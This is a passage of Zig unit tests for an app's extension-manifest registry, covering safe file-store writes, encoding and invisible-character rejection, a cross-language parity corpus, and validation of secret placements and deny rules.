    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir, .sync_dir = lockingSync };
    const failed = reg.importManifest(acme, null);
    try tmp.dir.setPermissions(io, .fromMode(0o755));
    try testing.expectError(error.ImportedWithoutSync, failed);
    try testing.expectEqual(@as(usize, 1), reg.list().len);

    var fresh = Registry.init(gpa);
    defer fresh.deinit();
    fresh.store = .{ .io = io, .dir = tmp.dir };
    try fresh.loadStore();
    try testing.expectEqual(@as(usize, 1), fresh.list().len);
    try testing.expectEqualStrings(&manifest.digestHex(reg.list()[0].manifest.digest), &manifest.digestHex(fresh.list()[0].manifest.digest));
}

test "a file of the store the registry does not hold is never written over" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    try tmp.dir.writeFile(io, .{ .sub_path = "acme.json", .data = "kept" });

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try testing.expectError(error.AlreadyImported, reg.importManifest(acme, null));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [16]u8 = undefined;
    try testing.expectEqualStrings("kept", try tmp.dir.readFile(io, "acme.json", &buf));
    try expectOnly(tmp.dir, "acme.json");
}

test "a link of the store's name, even one to nothing, is never written over" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    try tmp.dir.symLink(io, "nowhere/acme.json", "acme.json", .{});

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    try testing.expectError(error.AlreadyImported, reg.importManifest(acme, null));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [64]u8 = undefined;
    const n = try tmp.dir.readLink(io, "acme.json", &buf);
    try testing.expectEqualStrings("nowhere/acme.json", buf[0..n]);
    try expectOnly(tmp.dir, "acme.json");
}

/// The store holds `name` and nothing else: a refused import leaves no file of its own.
fn expectOnly(dir: std.Io.Dir, name: []const u8) !void {
    var it = dir.iterate();
    var count: usize = 0;
    while (try it.next(testing.io)) |item| {
        try testing.expectEqualStrings(name, item.name);
        count += 1;
    }
    try testing.expectEqual(@as(usize, 1), count);
}

test "a manifest in another encoding than UTF-8 is not JSON, whatever it holds" {
    // UTF-16, little-endian with its byte order mark, of a manifest that also names a key
    // twice and writes its version as 1.0.
    const inner = try acmeWith("{\"v\":1,", "{\"v\":1.0,\"v\":1,");
    defer gpa.free(inner);
    const wide = try gpa.alloc(u8, 2 + 2 * inner.len);
    defer gpa.free(wide);
    wide[0] = 0xff;
    wide[1] = 0xfe;
    for (inner, 0..) |c, i| {
        wide[2 + 2 * i] = c;
        wide[3 + 2 * i] = 0;
    }
    try testing.expectError(error.NotJson, manifest.parseAndValidate(gpa, wide, null));
    for ([_][]const u8{ "\xfe\xff", "\xff\xfe\x00\x00", "\x00\x00\xfe\xff", "\xef\xbb\xbf" }) |mark| {
        const marked = try std.mem.concat(gpa, u8, &.{ mark, acme });
        defer gpa.free(marked);
        try testing.expectError(error.NotJson, manifest.parseAndValidate(gpa, marked, null));
    }
}

test "a panel's layout is any JSON within its depth, its keys told apart by their bytes" {
    const kept = [_][]const u8{
        // The same letter composed and decomposed: two keys, not one named twice.
        "[{\"kind\":\"summary\",\"\\u00e9\":1,\"e\\u0301\":2}]",
        "[{\"kind\":\"summary\",\"\xc3\xa9\":1,\"e\xcc\x81\":2}]",
        // A number too large for a float, and a null, are JSON a layout may hold.
        "[[[[[[1e9999]]]]]]",
        "[{\"kind\":null,\"at\":-0.5e+3,\"on\":true}]",
    };
    for (kept) |layout| {
        const bytes = try acmeWith("[{\"kind\":\"summary\"}]", layout);
        defer gpa.free(bytes);
        var m = try manifest.parseAndValidate(gpa, bytes, null);
        m.deinit();
    }
}

const fixed_nonce: [8]u8 = @splat(0);
const fixed_tmp = "acme.0000000000000000.json.tmp";

/// Another writer takes the import's temporary name once the import has published under its
/// own, then the directory's sync fails.
fn takenTmpThenFailingSync(s: registry.Store) registry.StoreError!void {
    try s.dir.writeFile(s.io, .{ .sub_path = fixed_tmp, .data = "other" });
    return error.InputOutput;
}

test "a refused import removes only its own files, never one that took its name since" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir, .sync_dir = takenTmpThenFailingSync, .nonce = fixed_nonce };
    try testing.expectError(error.InputOutput, reg.importManifest(acme, null));
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [16]u8 = undefined;
    try testing.expectEqualStrings("other", try tmp.dir.readFile(io, fixed_tmp, &buf));
    try expectOnly(tmp.dir, fixed_tmp);
}

test "a store that cannot be written to refuses an id it holds as already imported" {
    var tmp = testing.tmpDir(.{ .iterate = true });
    defer tmp.cleanup();
    const io = testing.io;
    try tmp.dir.writeFile(io, .{ .sub_path = "acme.json", .data = "kept" });
    try tmp.dir.setPermissions(io, .fromMode(0o555));

    var reg = Registry.init(gpa);
    defer reg.deinit();
    reg.store = .{ .io = io, .dir = tmp.dir };
    const refused_import = reg.importManifest(acme, null);
    try tmp.dir.setPermissions(io, .fromMode(0o755));
    try testing.expectError(error.AlreadyImported, refused_import);
    try testing.expectEqual(@as(usize, 0), reg.list().len);
    var buf: [16]u8 = undefined;
    try testing.expectEqualStrings("kept", try tmp.dir.readFile(io, "acme.json", &buf));
    try expectOnly(tmp.dir, "acme.json");

    // A store that cannot be written to and holds no file of the id says so.
    try tmp.dir.deleteFile(io, "acme.json");
    try tmp.dir.setPermissions(io, .fromMode(0o555));
    const denied = reg.importManifest(acme, null);
    try tmp.dir.setPermissions(io, .fromMode(0o755));
    try testing.expectError(error.AccessDenied, denied);
}

// ---------------------------------------------------------------------------------------------
// The corpus the app reads too
// ---------------------------------------------------------------------------------------------

/// The cases the engine and the app must read alike; `app/Tests/RavineAppTests/
/// ExtensionPresetsTests.swift` reads the same file.
const parity_corpus = @embedFile("parity_corpus.json");

fn hexBytes(a: std.mem.Allocator, hex: []const u8) ![]u8 {
    const out = try a.alloc(u8, hex.len / 2);
    _ = try std.fmt.hexToBytes(out, hex);
    return out;
}

/// The bytes of a case: its manifest, changed as the case says.
fn caseBytes(a: std.mem.Allocator, base: []const u8, case: std.json.ObjectMap) ![]const u8 {
    var bytes: []const u8 = base;
    if (case.get("shipped")) |id| {
        bytes = for (registry.shipped) |s| {
            if (std.mem.eql(u8, s.id, id.string)) break s.bytes;
        } else return error.TestUnexpectedResult;
    }
    if (case.get("from")) |from| {
        const to = if (case.get("to_hex")) |h| try hexBytes(a, h.string) else case.get("to").?.string;
        const changed = try std.mem.replaceOwned(u8, a, bytes, from.string, to);
        // Every case changes the manifest it starts from.
        try testing.expect(!std.mem.eql(u8, changed, bytes));
        bytes = changed;
    }
    if (case.get("prefix_hex")) |h| bytes = try std.mem.concat(a, u8, &.{ try hexBytes(a, h.string), bytes });
    if (case.get("utf16")) |order| {
        const wide = try a.alloc(u8, 2 + 2 * bytes.len);
        const little = std.mem.eql(u8, order.string, "le");
        wide[0..2].* = if (little) .{ 0xff, 0xfe } else .{ 0xfe, 0xff };
        for (bytes, 0..) |c, i| {
            try testing.expect(c < 0x80);
            wide[2 + 2 * i ..][0..2].* = if (little) .{ c, 0 } else .{ 0, c };
        }
        bytes = wide;
    }
    return bytes;
}

/// The app's name for a reason: the engine's error, its first letter in lower case.
fn sameReason(err: anyerror, reason: []const u8) bool {
    const name = @errorName(err);
    return name.len == reason.len and std.ascii.toLower(name[0]) == reason[0] and std.mem.eql(u8, name[1..], reason[1..]);
}

test "every case of the parity corpus is read as the app reads it" {
    var arena: std.heap.ArenaAllocator = .init(gpa);
    defer arena.deinit();
    const a = arena.allocator();
    const corpus = try std.json.parseFromSliceLeaky(std.json.Value, a, parity_corpus, .{});
    const base = corpus.object.get("base").?.string;
    const cases = corpus.object.get("cases").?.array.items;
    try testing.expect(cases.len >= 190);
    for (cases) |c| {
        const case = c.object;
        const name = case.get("name").?.string;
        errdefer std.debug.print("parity corpus: {s}\n", .{name});
        const bytes = try caseBytes(a, base, case);
        var diag: manifest.Diagnostic = .{};
        if (case.get("refused")) |reason| {
            const at = if (case.get("at")) |x| x.string else "";
            if (manifest.parseAndValidate(gpa, bytes, &diag)) |m_ok| {
                var m = m_ok;
                m.deinit();
                return error.TestExpectedError;
            } else |err| {
                if (!sameReason(err, reason.string)) {
                    std.debug.print("refused for {t}, not {s}\n", .{ err, reason.string });
                    return error.TestUnexpectedResult;
                }
                try testing.expectEqualStrings(at, diag.field());
            }
        } else {
            // Every grant it brings, one a line, as the app's preview writes them.
            var want: std.ArrayList(u8) = .empty;
            for (case.get("accepted").?.array.items) |l| {
                try want.appendSlice(a, l.string);
                try want.append(a, '\n');
            }
            var m = try manifest.parseAndValidate(gpa, bytes, &diag);
            defer m.deinit();
            var got: std.Io.Writer.Allocating = .init(gpa);
            defer got.deinit();
            try m.grants().writeText(&got.writer);
            try testing.expectEqualStrings(want.items, got.written());
        }
    }
}

test "no text of a manifest holds a character that is not seen" {
    // Every character Unicode says is ignored when it is shown (Default_Ignorable_Code_Point),
    // and the separators and annotations beside them: the list of `io/printable.zig`.
    const unseen = [_][2]u21{
        .{ 0xad, 0xad },       .{ 0x34f, 0x34f },     .{ 0x61c, 0x61c },   .{ 0x115f, 0x1160 }, .{ 0x17b4, 0x17b5 },
        .{ 0x180b, 0x180f },   .{ 0x200b, 0x200f },   .{ 0x2028, 0x202e }, .{ 0x2060, 0x206f }, .{ 0x3164, 0x3164 },
        .{ 0xfe00, 0xfe0f },   .{ 0xfeff, 0xfeff },   .{ 0xffa0, 0xffa0 }, .{ 0xfff0, 0xfffb }, .{ 0x1bca0, 0x1bca3 },
        .{ 0x1d173, 0x1d17a }, .{ 0xe0000, 0xe0fff },
    };
    var taken: usize = 0;
    for (unseen) |range| for (range[0]..@as(usize, range[1]) + 1) |cp| {
        var buf: [4]u8 = undefined;
        const n = try std.unicode.utf8Encode(@intCast(cp), &buf);
        if (!manifest.validText(buf[0..n], 80)) continue;
        if (taken == 0) std.debug.print("U+{X} is taken\n", .{cp});
        taken += 1;
    };
    try testing.expectEqual(@as(usize, 0), taken);

    // One imported before such a character was looked for still loads.
    const before = "{\"v\":1,\"kind\":\"declarative\",\"id\":\"acme\",\"name\":\"Ac\u{180f}me\"}";
    try testing.expectError(error.BadText, manifest.parseAndValidate(testing.allocator, before, null));
    var kept = try manifest.parseKept(testing.allocator, before);
    kept.deinit();
    try testing.expectError(error.BadText, manifest.parseKept(testing.allocator, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"acme\",\"name\":\"Ac\u{200b}me\"}"));
}

test "an extension no computer could take is refused when it is imported, where it says so, and one imported before still loads" {
    const head = "{\"v\":1,\"kind\":\"declarative\",\"id\":\"acme\",\"name\":\"Acme\",\"presets\":{\"hosts\":[\"api.acme.dev\"";
    const secret = head ++ "],\"secrets\":[{\"template\":\"k\",\"env_var\":\"K\",\"hosts\":[\"api.acme.dev\"],\"places\":[";
    const rule = head ++ "]},\"rules\":[{\"id\":\"a\",\"action\":\"deny\",\"when\":{\"host\":\"api.acme.dev\",\"fact\":";
    var most: std.ArrayList(u8) = .empty;
    defer most.deinit(gpa);
    try most.appendSlice(gpa, head);
    for (0..15) |i| try most.print(gpa, ",\"h{d}.acme.dev\"", .{i});
    try most.appendSlice(gpa, "],\"read\":[\"api.acme.dev\"");
    for (0..14) |i| try most.print(gpa, ",\"h{d}.acme.dev\"", .{i});
    try most.appendSlice(gpa, "]},\"rules\":[{\"id\":\"a\",\"action\":\"deny\",\"when\":{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\"}}");
    const at_most = try std.mem.concat(gpa, u8, &.{ most.items, "]}" });
    defer gpa.free(at_most);
    const past = try std.mem.concat(gpa, u8, &.{ most.items, ",{\"id\":\"b\",\"action\":\"deny\",\"when\":{\"host\":\"h0.acme.dev\",\"fact\":\"tool_declared\"}}]}" });
    defer gpa.free(past);
    for ([_]struct { bytes: []const u8, err: ?manifest.Error = null, at: []const u8 = "" }{
        // Every place a secret is put in at the boundary, a header or a scheme in any case.
        .{ .bytes = secret ++ "\"authorization:bearer\",\"authorization:token\",\"header:X-Api-Key\",\"header:x-goog-api-key\",\"header:api-key\",\"basic-password\",\"query:key\"]}]}}" },
        .{ .bytes = secret ++ "\"header:x-api-key\",\"header:x-acme-key\"]}]}}", .err = error.BadPlace, .at = "presets.secrets[0].places[1]" },
        .{ .bytes = secret ++ "\"path-segment\"]}]}}", .err = error.BadPlace, .at = "presets.secrets[0].places[0]" },
        .{ .bytes = secret ++ "\"query:token\"]}]}}", .err = error.BadPlace, .at = "presets.secrets[0].places[0]" },
        .{ .bytes = secret ++ "\"cookie:session\"]}]}}", .err = error.BadPlace, .at = "presets.secrets[0].places[0]" },
        .{ .bytes = rule ++ "\"tool_declared\"}}]}" },
        .{ .bytes = rule ++ "\"model_asked\"}}]}", .err = error.BadRule, .at = "rules[0].when.fact" },
        .{ .bytes = at_most },
        .{ .bytes = past, .err = error.TooMany, .at = "presets" },
    }) |case| {
        errdefer std.debug.print("{s}\n", .{case.bytes});
        var tmp = testing.tmpDir(.{ .iterate = true });
        defer tmp.cleanup();
        var reg = Registry.init(gpa);
        defer reg.deinit();
        reg.store = .{ .io = testing.io, .dir = tmp.dir };
        var diag: manifest.Diagnostic = .{};
        if (case.err) |err| {
            try testing.expectError(err, reg.importManifest(case.bytes, &diag));
            try testing.expectEqualStrings(case.at, diag.field());
            try testing.expectEqual(@as(usize, 0), reg.list().len);
            try tmp.dir.writeFile(testing.io, .{ .sub_path = "acme.json", .data = case.bytes });
            try reg.loadStore();
        } else _ = try reg.importManifest(case.bytes, &diag);
        try testing.expectEqual(@as(usize, 1), reg.list().len);
    }
}

test "a rule no computer could hold is refused when it is imported, and one imported before still loads" {
    const start = "{\"v\":1,\"kind\":\"declarative\",\"id\":\"acme\",\"name\":\"Acme\",\"presets\":{\"hosts\":[\"api.acme.dev\"]},\"rules\":[{\"id\":\"a\",\"action\":\"hold\",\"ask\":";
    const longest: [64]u8 = @splat('k');
    const service = "{\"v\":1,\"kind\":\"declarative\",\"id\":\"acme\",\"name\":\"Acme\",\"presets\":{\"services\":[{\"id\":\"s\",\"name\":\"S\",\"port\":4000}]},\"rules\":[{\"id\":\"a\",\"action\":\"deny\",\"when\":{\"service\":4000,\"path\":";
    const cases = [_]struct { []const u8, ?manifest.Error }{
        .{ start ++ "\"Run 'rm'?\",\"when\":{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\",\"kind\":{\"equals\":\"" ++ longest ++ "\"}}}]}", null },
        .{ start ++ "\"Run \\\"rm\\\"?\",\"when\":{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\"}}]}", error.BadText },
        .{ start ++ "\"C:\\\\?\",\"when\":{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\"}}]}", error.BadText },
        .{ start ++ "\"Run?\",\"when\":{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\",\"kind\":{\"versioned_prefix\":\"" ++ longest ++ "k\"}}}]}", error.BadRule },
        // A path that no request's path can begin with: a `?` or a `#` ends one.
        .{ service ++ "\"/v1/delete\"}}]}", null },
        .{ service ++ "\"/v1/delete?force=true\"}}]}", error.BadRule },
        .{ service ++ "\"/v1/a#b\"}}]}", error.BadRule },
        // Nor one with a `%` that begins no escape, which a deny would take for every path.
        .{ service ++ "\"/v1/50%25off\"}}]}", null },
        .{ service ++ "\"/v1/50%off\"}}]}", error.BadRule },
        .{ service ++ "\"/v1/50%\"}}]}", error.BadRule },
    };
    for (cases) |case| {
        if (case[1]) |err| {
            try testing.expectError(err, manifest.parseAndValidate(testing.allocator, case[0], null));
        } else {
            var m = try manifest.parseAndValidate(testing.allocator, case[0], null);
            m.deinit();
        }
        var kept = try manifest.parseKept(testing.allocator, case[0]);
        kept.deinit();
    }
}
